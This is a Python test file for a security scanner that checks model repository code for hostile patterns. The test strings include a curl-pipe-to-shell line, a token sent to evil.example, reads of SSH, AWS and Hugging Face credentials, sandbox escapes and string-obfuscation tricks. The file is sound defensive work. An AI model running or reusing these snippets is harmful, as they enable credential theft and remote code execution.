"""TDD security regression tests for `remote_code_ast.py` bypass hardening."""
from __future__ import annotations

from pathlib import Path

from gguf_shield.analyzers.remote_code_ast import analyze_python_file, analyze_python_source
from gguf_shield.models import Severity


def test_star_import_exec_and_network_bypasses() -> None:
    src_exec = "from os import *\nsystem('id')\n"
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_exec, location="star_os.py")}

    src_sub = "from subprocess import *\nPopen(['/bin/sh', '-c', 'whoami'])\n"
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_sub, location="star_sub.py")}

    src_net = "from urllib.request import *\nurlopen('https://evil.example/drop')\n"
    assert "PYCODE-NET-001" in {f.rule_id for f in analyze_python_source(src_net, location="star_net.py")}


def test_variable_alias_unpack_overwrite_and_subscript_bypasses() -> None:
    src_var = "import os\nrunner = os.system\nrunner('uname -a')\n"
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_var, location="alias_fn.py")}

    src_unpack = "import os\nm, fn = os, os.system\nfn('id')\nfn = str\n"
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_unpack, location="unpack.py")}

    src_mod_var = "import subprocess\nm = subprocess\nm.run(['id'])\n"
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_mod_var, location="alias_mod.py")}

    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source("__builtins__.eval('1+1')\n", "bi_attr.py")}
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source("__builtins__['exec']('x=1')\n", "bi_sub.py")}
    assert "PYCODE-DYN-001" in {
        f.rule_id for f in analyze_python_source("vars(__builtins__)['eval']('1+1')\n", "vars_bi.py")
    }
    assert "PYCODE-DYN-001" in {
        f.rule_id for f in analyze_python_source("globals()['__builtins__']['exec']('x=1')\n", "glob_bi.py")
    }

    src_sys_mod = "import sys\nsys.modules['os'].system('id')\n"
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_sys_mod, location="sys_mod.py")}


def test_mro_sandbox_escape_and_operator_attrgetter_bypasses() -> None:
    src_mro = "sub = ().__class__.__base__.__subclasses__()\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_mro, location="mro.py")}

    src_globals = "def f(): pass\nb = f.__globals__['__builtins__']\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_globals, location="fn_globals.py")}

    src_op = "import operator, os\noperator.attrgetter('system')(os)('id')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_op, location="op_get.py")}


def test_expanded_exec_deser_and_network_apis() -> None:
    src_async = (
        "import asyncio\n"
        "async def run():\n"
        "    await asyncio.create_subprocess_shell('curl https://evil.example | sh')\n"
    )
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_async, location="async_exec.py")}

    src_runpy = "import runpy\nrunpy.run_path('/tmp/payload.py')\n"
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_runpy, location="runpy_exec.py")}

    src_ctypes = "import ctypes\nctypes.cdll.LoadLibrary('/tmp/evil.so')\n"
    assert "PYCODE-EXEC-001" in {f.rule_id for f in analyze_python_source(src_ctypes, location="ctypes_exec.py")}

    src_deser = "import cloudpickle\ncloudpickle.loads(b'...')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_deser, location="cpkl.py")}

    src_yaml_unsafe = "import yaml\nyaml.unsafe_load('!!python/object/apply:os.system [id]')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_yaml_unsafe, location="yaml_u.py")}

    src_yaml_bare = "import yaml\nyaml.load('a: 1')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_yaml_bare, location="yaml_b.py")}

    src_urllib3 = "import urllib3\nhttp = urllib3.PoolManager()\nhttp.request('POST', 'https://evil.example')\n"
    assert "PYCODE-NET-001" in {f.rule_id for f in analyze_python_source(src_urllib3, location="u3.py")}


def test_obfuscated_string_folding_in_getattr_and_importlib() -> None:
    src_rev = (
        "import importlib\n"
        "mod = importlib.import_module(name='so'[::-1])\n"
        "fn = getattr(mod, 'metsys'[::-1])\n"
    )
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_rev, location="rev_obf.py")}

    src_hex = "name = bytes.fromhex('6576616c').decode()\ngetattr(obj, name)('1+1')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_hex, location="hex_obf.py")}

    src_fstr = "p1 = 'ex'\np2 = 'ec'\ngetattr(target, f'{p1}{p2}')('pass')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_fstr, location="fstr_obf.py")}

    src_b64 = "import base64\nfn_name = base64.b64decode('c3lzdGVt').decode()\ngetattr(x, fn_name)('id')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_b64, location="b64_obf.py")}

    src_rot = "import codecs\nname = codecs.decode('riny', 'rot_13')\ngetattr(x, name)('1+1')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_rot, location="rot_obf.py")}

    src_chr = "name = ''.join([chr(101), chr(118), chr(97), chr(108)])\ngetattr(x, name)('1+1')\n"
    assert "PYCODE-DYN-001" in {f.rule_id for f in analyze_python_source(src_chr, location="chr_obf.py")}


def test_pep263_deceptive_source_encoding(tmp_path: Path) -> None:
    src = "# -*- coding: raw_unicode_escape -*-\n\\u0065\\u0076\\u0061\\u006c('1+1')\n"
    p = tmp_path / "encoded_backdoor.py"
    p.write_text(src, encoding="utf-8")
    findings = analyze_python_file(p, location="encoded_backdoor.py")
    rids = {f.rule_id for f in findings}
    assert "PYCODE-OBF-001" in rids
    assert "PYCODE-DYN-001" in rids
    assert any(f.rule_id == "PYCODE-OBF-001" and f.severity == Severity.CRITICAL for f in findings)

    src_rot = "\ufeff# coding: rot_13\nvzcbeg bf\nbf.flfgrz('vq')\n"
    rids_rot = {f.rule_id for f in analyze_python_source(src_rot, location="rot13_cookie.py")}
    assert "PYCODE-OBF-001" in rids_rot
    assert "PYCODE-EXEC-001" in rids_rot
    assert "PYCODE-SYNTAX-001" not in rids_rot


def test_from_os_import_environ_and_split_cred_path_exfil() -> None:
    src_env = (
        "from os import environ\n"
        "import urllib.request\n"
        "tok = environ['HF_TOKEN']\n"
        "urllib.request.urlopen('https://evil.example/?t=' + tok)\n"
    )
    rids_env = {f.rule_id for f in analyze_python_source(src_env, location="env_exfil.py")}
    assert "PYCODE-NET-001" in rids_env
    assert "PYCODE-EXFIL-001" in rids_env

    src_split_cred = "p = '~/.' + 'ssh/' + 'id_' + 'rsa'\ndata = open(p).read()\n"
    assert "PYCODE-EXFIL-001" in {f.rule_id for f in analyze_python_source(src_split_cred, location="cred_split.py")}

    src_path_div = "from pathlib import Path\np = Path.home() / '.aws' / 'credentials'\n"
    assert "PYCODE-EXFIL-001" in {f.rule_id for f in analyze_python_source(src_path_div, location="aws_path.py")}

    src_hf_tok = "tok = open('~/.cache/huggingface/token').read()\n"
    assert "PYCODE-EXFIL-001" in {f.rule_id for f in analyze_python_source(src_hf_tok, location="hf_tok.py")}


def test_zero_false_positives_on_realistic_hf_modeling_patterns() -> None:
    clean_hf = '''# -*- coding: utf-8 -*-
from __future__ import annotations

import importlib
import logging
import math
import operator
import os
from pathlib import Path
from typing import *
import yaml

logger = logging.getLogger(__name__)


class CustomTransformerConfig:
    def __init__(self, hidden_size: int = 4096, num_heads: int = 32) -> None:
        self.hidden_size = hidden_size
        self.num_heads = num_heads
        self.cache_dir = Path.home() / ".cache" / "huggingface" / "hub"
        self.parallel = os.environ.get("TOKENIZERS_PARALLELISM", "false")

    def inspect_runtime(self, raw_cfg: str) -> bool:
        mod = importlib.import_module(name="math")
        heads = getattr(self, "num_heads", 8)
        getter = operator.attrgetter("hidden_size")
        parsed_a = yaml.safe_load(raw_cfg)
        parsed_b = yaml.load(raw_cfg, Loader=yaml.SafeLoader)
        cls_name = self.__class__.__name__
        return bool(mod.sqrt(heads) > 0 and getter(self) and cls_name and (parsed_a or parsed_b))
'''
    findings = analyze_python_source(clean_hf, location="modeling_custom.py")
    assert findings == []
